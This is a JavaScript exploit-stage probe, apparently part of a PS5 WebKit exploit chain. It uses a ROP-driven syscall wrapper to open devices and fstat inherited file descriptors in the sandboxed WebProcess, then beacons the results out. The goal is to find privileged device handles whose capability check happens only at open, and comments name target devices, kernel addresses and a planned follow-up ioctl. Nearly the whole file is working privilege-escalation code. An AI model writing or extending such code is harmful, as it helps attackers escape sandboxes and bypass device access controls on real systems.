// cap-62 BORROW probe — WebProcess inherited fd-table inventory
//
// Thesis (see memory cap62-borrow-angle-closed): the kernel never lends/swaps cap-62
// to a caller that lacks it, BUT several cdevs gate cap-62/authid at d_open and NOT at
// d_ioctl (authority baked into the fd). If the sandboxed WebProcess inherited an
// already-open fd to one of those nodes from its privileged launcher, we borrow that
// authority with no kernel write. Confirmed asymmetric device from the Angle-4 static
// audit: icc_device_power (open gate 0x8052AF50 = cap-62; ioctl 0x8052AF70 no re-check).
// Other same-shape candidates: deci5, sc_fw_update, pup_update, cloudsd2, dbggc, sdma.
//
// THIS PROBE IS NON-DESTRUCTIVE AND CANNOT PANIC. It only fstat()s fds 0..MAXFD-1 (reads,
// no ioctl, no write) and opens a handful of KNOWN devices (O_NONBLOCK) for calibration.
// It answers: which fds does WebKit inherit, which are char devices, what is each one's
// st_rdev — and, by diffing against the calibration opens (/dev/null, /dev/dce, ...), it
// pins the exact st_rdev field layout + major-number scheme so inherited char-dev rdevs
// can be mapped to a driver OFFLINE. Any char-device fd whose rdev is NOT one we opened
// ourselves is an inherited device = the lead: cross-ref its rdev-major to the gated-cdev
// set. (Naming an unopenable gated node needs the follow-up kern.proc.filedesc probe.)
//
// Swap over payload.js. Fallbacks: devsweep.js (open-sweep), payload.f12.js (leak).

const SYS_OPEN = 0x5;
const SYS_FSTAT = 0xbd;
// O_RDWR (=2), O_NONBLOCK (=0x4) come from core.js — do not redeclare.

const MAXFD = 96;        // inherited fds realistically live below this; capped (no silent trunc — reported)
const STAT_SIZE = 128;   // struct stat is 120 B on this ABI; 128 rounds up with slack

// struct stat field offsets (FreeBSD pre-ino64 best-guess; VERIFIED offline from the raw
// dumps of the calibration fds, whose identity we know). Parsed AND dumped raw so an
// offset error is self-correcting from the hex.
const ST_DEV = 0x00;   // u32
const ST_MODE = 0x08;  // u16
const ST_UID = 0x0c;   // u32
const ST_GID = 0x10;   // u32
const ST_RDEV = 0x14;  // u32

const S_IFMT = 0xf000;
const TYPE_NAME = {
  0x1000: 'FIFO', 0x2000: 'CHR', 0x4000: 'DIR',
  0x6000: 'BLK', 0x8000: 'REG', 0xa000: 'LNK', 0xc000: 'SOCK',
};

// Known devices to open for calibration. Their returned fds appear in the same sweep,
// giving a ground-truth (name -> rdev, major scheme, exact st_rdev offset) decoder.
const CALIB = ['/dev/null', '/dev/zero', '/dev/dce', '/dev/sce_zlib', '/dev/urandom'];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let inv = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const calls = [];

  // 1) Calibration opens FIRST so the fds exist before the fstat sweep below picks them up.
  for (const nm of CALIB) {
    const path = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
    write8(path + nm.length, 0);
    calls.push(poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]));
  }

  // 2) fstat(fd, &stat[fd]) for fd in 0..MAXFD-1. Each needs its OWN buffer (poc_main
  //    reads them all after the whole ROP plan has run).
  const stat_off = new Array(MAXFD);
  for (let fd = 0; fd < MAXFD; fd++) {
    const buf = malloc(STAT_SIZE);
    for (let k = 0; k < STAT_SIZE; k += 8) write64(buf + k, 0); // zero so a skipped write is visible
    stat_off[fd] = buf - backing;
    calls.push(poc_syscall(SYS_FSTAT, [fd, buf]));
  }

  // getpid auto-prepended at slot 0: calib[j] at slot 1+j, fstat[fd] at slot 1+CALIB.length+fd.
  inv = {
    backing,
    calib_slot0: 1,
    fstat_slot0: 1 + CALIB.length,
    stat_off,
  };
  return calls;
}

function beacon_hex(tag, off, len) {
  let s = '';
  for (let i = 0; i < len; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0');
  beacon(tag, `${s}`);
}

function poc_main() {
  if (!inv) {
    beacon('FDINV', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u16 = (off) => stage_view.getUint16(off, true);
  const u32 = (off) => stage_view.getUint32(off, true) >>> 0;
  const hx = (n) => '0x' + (n >>> 0).toString(16);

  // Calibration fds -> known identity (for the offline rdev/offset decoder).
  const calib_fd = {}; // fd number -> name
  for (let j = 0; j < CALIB.length; j++) {
    const fd = slot(inv.calib_slot0 + j);
    if (fd >= 0) calib_fd[fd] = CALIB[j];
    beacon('CALIB', `${CALIB[j]} fd=${fd}`);
  }
  flush_beacons();

  const chr = [];     // inherited (not opened-by-us) char devices = the leads
  const chr_all = []; // every char device incl. calibration
  let nvalid = 0;

  for (let fd = 0; fd < MAXFD; fd++) {
    const ret = slot(inv.fstat_slot0 + fd);
    if (ret < 0) continue; // -9 EBADF etc: fd not open
    nvalid++;
    const off = inv.stat_off[fd]; // relative to backing: stage_view is indexed from backing, NOT absolute
    const mode = u16(off + ST_MODE);
    const type = mode & S_IFMT;
    const tname = TYPE_NAME[type] || hx(type);
    const dev = u32(off + ST_DEV);
    const rdev = u32(off + ST_RDEV);
    const uid = u32(off + ST_UID);
    const gid = u32(off + ST_GID);
    const label = calib_fd[fd] ? ` <${calib_fd[fd]}>` : '';

    beacon('FD', `fd=${fd} type=${tname} mode=${hx(mode)} dev=${hx(dev)} rdev=${hx(rdev)} uid=${uid} gid=${gid}${label}`);

    if (type === 0x2000) { // S_IFCHR
      chr_all.push(fd);
      // dump the raw stat head so st_rdev offset is verifiable offline vs the known calib fds
      beacon_hex(`STAT_fd${fd}`, off, 0x30);
      if (!calib_fd[fd]) chr.push({ fd, rdev, dev, mode });
    }
    if ((fd & 7) === 7) flush_beacons();
  }
  flush_beacons();

  // Decode: which calibration majors did we learn? (major = rdev >> 8 on classic makedev,
  // but PS5 make_dev assigns dynamically — report raw so the offline map is exact.)
  const calib_rdev = [];
  for (let fd = 0; fd < MAXFD; fd++) {
    if (calib_fd[fd]) {
      const off = inv.stat_off[fd];
      calib_rdev.push(`${calib_fd[fd]}:rdev=${hx(u32(off + ST_RDEV))}`);
    }
  }
  beacon('FDINV', `valid=${nvalid}/${MAXFD} (capped at ${MAXFD}) chr=${chr_all.length} inherited_chr=${chr.length}`);
  beacon('FDINV', `calib_rdev=[${calib_rdev.join(' ')}]`);
  beacon('FDINV', `inherited_chr_rdevs=[${chr.map((c) => `fd${c.fd}:${hx(c.rdev)}`).join(' ')}]`);
  flush_beacons();
  // Next: map each inherited_chr rdev offline to a cdevsw node; any that resolves to a
  // cap-62/authid-gated node (icc/deci5/sc_fw_update/pup_update/cloudsd2/dbggc/sdma) is the
  // borrow lead — then fire that node's UNGATED ioctl in a follow-up probe.
}
